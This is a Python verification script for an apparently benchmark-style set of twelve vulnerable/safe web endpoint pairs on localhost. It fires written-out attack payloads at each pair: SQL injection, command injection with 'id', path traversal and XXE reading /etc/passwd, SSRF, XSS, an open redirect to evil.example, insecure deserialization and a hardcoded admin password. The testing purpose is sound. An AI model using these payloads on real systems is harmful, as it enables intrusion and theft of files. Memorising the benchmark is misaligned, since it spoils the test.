"""Ground truth: send the same crafted attack to the vulnerable (V) and safe (S) endpoint of each pair.
A pair is verified when the attack succeeds on V and fails on S.
Usage: python3 verify.py <serialised-object-file> <output-csv>"""
import base64
import csv
import hashlib
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

from lcg import predict_next
from pairs import PAIRS

BASE = "http://localhost:8080"
SERIALISED = open(sys.argv[1], "rb").read()
OUT = sys.argv[2]


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def call(method, path, params=None, form=None, body=None, ctype=None):
    url = BASE + path
    if params:
        url += "?" + urllib.parse.urlencode(params)
    data, headers = None, {}
    if form is not None:
        data = urllib.parse.urlencode(form).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    if body is not None:
        data = body if isinstance(body, bytes) else body.encode()
        headers["Content-Type"] = ctype
    request = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with OPENER.open(request, timeout=30) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), dict(resp.headers)
    except urllib.error.HTTPError as err:
        return err.code, err.read().decode("utf-8", "replace"), dict(err.headers)
    except Exception as err:  # connection problems count as "attack failed"
        return 0, f"{type(err).__name__}: {err}", {}


def short(text, n=70):
    return " ".join(str(text).split())[:n]


def t01(x):
    status, body, _ = call("GET", f"/{x}01/users", {"name": "' OR '1'='1"})
    rows = len(json.loads(body)) if status == 200 else 0
    return rows >= 3, f"HTTP {status}, {rows} rows returned for name=' OR '1'='1"


def t02(x):
    status, body, _ = call("GET", f"/{x}02/echo", {"msg": "hi; id"})
    return "uid=" in body, f"HTTP {status}: {short(body)}"


def t03(x):
    status, body, _ = call("GET", f"/{x}03/file", {"name": "../../../../../../etc/passwd"})
    return "root:" in body, f"HTTP {status}: {short(body, 40)}"


def t04(x):
    status, body, _ = call("GET", f"/{x}04/fetch", {"url": "http://localhost:8080/internal/secret"})
    return "INTERNAL-SECRET-42" in body, f"HTTP {status}: {short(body, 40)}"


def t05(x):
    payload = "<script>alert(1)</script>"
    status, body, _ = call("GET", f"/{x}05/greet", {"name": payload})
    return payload in body, f"HTTP {status}: {short(body)}"


def t06(x):
    status, _, headers = call("GET", f"/{x}06/go", {"url": "https://evil.example/"})
    location = headers.get("Location", "")
    return 300 <= status < 400 and "evil.example" in location, f"HTTP {status}, Location={location}"


def t07(x):
    status, body, _ = call("POST", f"/{x}07/hash", form={"password": "secret"})
    md5 = hashlib.md5(b"secret").hexdigest()
    return body.strip() == md5, f"HTTP {status}: {short(body, 50)} (unsalted MD5 of 'secret' = {md5})"


def t08(x):
    outputs = [call("GET", f"/{x}08/encrypt", {"text": "A" * 16}) for _ in range(2)]
    if any(status != 200 for status, _, _ in outputs):
        return False, f"HTTP {outputs[0][0]}"
    raw = base64.b64decode(outputs[0][1])
    repeated = raw[0:8] == raw[8:16]
    deterministic = outputs[0][1] == outputs[1][1]
    return repeated and deterministic, f"identical blocks leak: {repeated}, same output twice: {deterministic}"


def t09(x):
    tokens = []
    for _ in range(3):
        status, body, _ = call("GET", f"/{x}09/token")
        if status != 200:
            return False, f"HTTP {status}"
        tokens.append(int(body.strip()))
    predicted = predict_next(tokens[0], tokens[1])
    return predicted == tokens[2], f"tokens {tokens}, predicted third = {predicted}"


def t10(x):
    status, body, _ = call("POST", f"/{x}10/admin", form={"password": "Adm1n-Pass-2026!"})
    return status == 200 and "ADMIN AREA" in body, f"HTTP {status}: {short(body, 40)} (password copied from source code)"


def t11(x):
    status, body, _ = call("POST", f"/{x}11/import", body=SERIALISED, ctype="application/octet-stream")
    return "java.util.Date" in body, f"HTTP {status}: {short(body, 60)}"


def t12(x):
    xml = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'
    status, body, _ = call("POST", f"/{x}12/parse", body=xml, ctype="application/xml")
    return "root:" in body, f"HTTP {status}: {short(body, 40)}"


TESTS = {"01": t01, "02": t02, "03": t03, "04": t04, "05": t05, "06": t06,
         "07": t07, "08": t08, "09": t09, "10": t10, "11": t11, "12": t12}

rows = []
print(f"{'Pair':<4} {'Vulnerability':<31} {'V attacked':<11} {'S attacked':<11} Verified")
for pid, name, cwe, owasp in PAIRS:
    v_ok, v_ev = TESTS[pid]("v")
    s_ok, s_ev = TESTS[pid]("s")
    verified = v_ok and not s_ok
    rows.append({"pair": pid, "vulnerability": name, "cwe": cwe, "owasp": owasp,
                 "v_exploited": v_ok, "s_exploited": s_ok, "verified": verified,
                 "v_evidence": v_ev, "s_evidence": s_ev})
    print(f"{pid:<4} {name:<31} {'exploited' if v_ok else 'FAILED':<11} {'exploited' if s_ok else 'blocked':<11} {'yes' if verified else 'NO'}")

with open(OUT, "w", newline="") as handle:
    writer = csv.DictWriter(handle, fieldnames=list(rows[0].keys()))
    writer.writeheader()
    writer.writerows(rows)
print(f"Verified pairs: {sum(r['verified'] for r in rows)} of {len(rows)}")
